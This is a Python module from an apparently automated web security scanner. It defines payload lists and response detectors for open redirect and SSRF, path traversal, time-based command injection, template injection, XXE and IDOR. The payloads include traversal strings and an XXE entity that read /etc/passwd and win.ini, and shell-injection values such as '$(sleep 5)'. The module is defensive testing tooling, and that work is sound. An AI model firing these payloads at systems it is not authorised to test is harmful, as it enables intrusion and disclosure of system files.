"""Detectors and payloads for injection-class vulnerabilities.

Kept separate from the agent loop so the *decision* logic — "does this response
prove the bug?" — is pure and unit-testable without touching the network. The
agent (``agent.py``) wires these into its adaptive probing and PoC validation.

Covers three classes the config-only scanners miss:
  * Open Redirect / SSRF   (CWE-601)
  * Path Traversal / LFI   (CWE-22)
  * OS Command Injection   (CWE-78, time-based)
"""

from __future__ import annotations

import re
from urllib.parse import urlparse

# -- Open redirect / SSRF ------------------------------------------------------

# Params whose names strongly imply they carry a URL/host to fetch or redirect.
REDIRECT_PARAM_HINTS = (
    "url", "uri", "redirect", "redirect_uri", "redirect_url", "return",
    "returnurl", "return_url", "next", "target", "dest", "destination",
    "continue", "goto", "out", "link", "callback", "image", "img", "fetch",
    "feed", "host", "domain", "site", "path", "file",
)

# Canary host used as the redirect/SSRF target. Never actually contacted; we
# only check whether the app is willing to send the client (or itself) there.
CANARY_HOST = "canary.security-audit.invalid"


def redirect_payloads(canary_host: str = CANARY_HOST) -> list[str]:
    """Payloads that attempt to redirect to / fetch an attacker-chosen host."""
    return [
        f"https://{canary_host}/",
        f"//{canary_host}/",
        f"https:/{canary_host}",  # some parsers collapse the missing slash
        f"http://{canary_host}@trusted.example.com/",
    ]


def param_looks_url_bound(param: str) -> bool:
    p = param.lower()
    return any(hint == p or hint in p for hint in REDIRECT_PARAM_HINTS)


def redirects_to_host(location: str, body: str, canary_host: str) -> bool:
    """True if a Location header or meta-refresh/JS sends the user to canary_host."""
    canary_host = canary_host.lower()
    if location:
        host = urlparse(location if "//" in location else "//" + location).hostname or ""
        if host.lower() == canary_host:
            return True
    if body:
        low = body.lower()
        # <meta http-equiv=refresh ... url=...canary...> or location='...canary...'
        if canary_host in low and re.search(
            r"(http-equiv=['\"]?refresh|location\s*[.=]|window\.location)", low
        ):
            return True
    return False


# -- Path traversal / LFI ------------------------------------------------------

TRAVERSAL_PAYLOADS = [
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
]

# Signatures that prove an OS file was actually read back.
_PASSWD_RE = re.compile(r"root:.*?:0:0:", re.M)
_WININI_RE = re.compile(r"\[(extensions|fonts|mci extensions)\]", re.I)


def lfi_signature(body: str) -> str:
    """Return a short label for a leaked system file, or '' if none present."""
    if not body:
        return ""
    if _PASSWD_RE.search(body):
        return "/etc/passwd contents (root:...:0:0:)"
    if _WININI_RE.search(body):
        return "windows win.ini contents"
    return ""


# -- OS command injection (time-based) -----------------------------------------

_CMDI_SLEEP = 5


def cmdi_payloads(seconds: int = _CMDI_SLEEP) -> list[str]:
    """Blind, time-based command-injection payloads across shell contexts."""
    s = seconds
    return [
        f"; sleep {s}",
        f"| sleep {s}",
        f"& sleep {s}",
        f"`sleep {s}`",
        f"$(sleep {s})",
        f"' ; sleep {s} ; '",
    ]


def is_time_delayed(baseline_secs: float, test_secs: float, sleep_secs: int) -> bool:
    """True if the test response was delayed by ~the injected sleep duration.

    Requires the delay to clearly exceed the baseline AND land near the sleep
    length, so ordinary latency jitter does not read as a finding.
    """
    threshold = sleep_secs * 0.7
    return test_secs - baseline_secs >= threshold and test_secs >= threshold


# -- Server-side template injection (SSTI) -------------------------------------

# Two distinctive factors; the product is unlikely to appear by chance, and the
# marker prefix makes "marker<product>" essentially impossible to hit randomly.
SSTI_A = 1024
SSTI_B = 977


def ssti_payloads(marker: str, a: int = SSTI_A, b: int = SSTI_B) -> list[str]:
    """Template payloads across engines that evaluate an arithmetic expression."""
    inner = f"{a}*{b}"
    return [
        marker + "{{" + inner + "}}",   # Jinja2 / Twig / Nunjucks
        marker + "${" + inner + "}",     # FreeMarker / JSP EL / Thymeleaf
        marker + "#{" + inner + "}",     # Ruby ERB attr / JSF
        marker + "<%= " + inner + " %>", # ERB
        marker + "{" + inner + "}",      # a few minimal engines
    ]


def ssti_evaluated(marker: str, body: str, a: int = SSTI_A, b: int = SSTI_B) -> bool:
    """True if the template engine computed the expression (marker+product present)."""
    if not body:
        return False
    return f"{marker}{a * b}" in body


# -- XML external entity (XXE) -------------------------------------------------


def xxe_payload(marker: str) -> str:
    """Classic in-band XXE: define a local-file entity and echo it back."""
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
        f"<data>{marker}&xxe;</data>"
    )


# -- Insecure direct object reference (IDOR) -----------------------------------

# Parameter names that commonly carry a direct object reference.
OBJECT_REF_HINTS = (
    "id", "uid", "userid", "user_id", "user", "account", "acct", "order",
    "order_id", "invoice", "doc", "docid", "document", "file", "fileid",
    "pid", "record", "ref", "object", "item", "profile", "customer", "cid",
)

_ERROR_MARKERS = ("not found", "forbidden", "access denied", "unauthorized",
                  "sign in", "log in", "login", "error 4", "404")


def param_looks_object_ref(param: str) -> bool:
    p = param.lower()
    if p.endswith("id") or p == "no" or p == "num":
        return True
    return any(p == h or h in p for h in OBJECT_REF_HINTS)


def idor_signal(base_body: str, other_status: int, other_body: str) -> bool:
    """Heuristic: a neighbouring id returned a *different, valid* object.

    Deliberately conservative — IDOR ultimately needs human judgement, so this
    only raises a signal, never an auto-confirmed finding.
    """
    if other_status != 200 or not other_body or len(other_body) < 50:
        return False
    low = other_body.lower()
    if any(m in low for m in _ERROR_MARKERS):
        return False
    if other_body == base_body:
        return False  # same object / static page — no cross-object access
    a, b = sorted((len(base_body), len(other_body)))
    # Similar size => same template rendering a different record (the IDOR shape).
    return b > 0 and a / b > 0.5
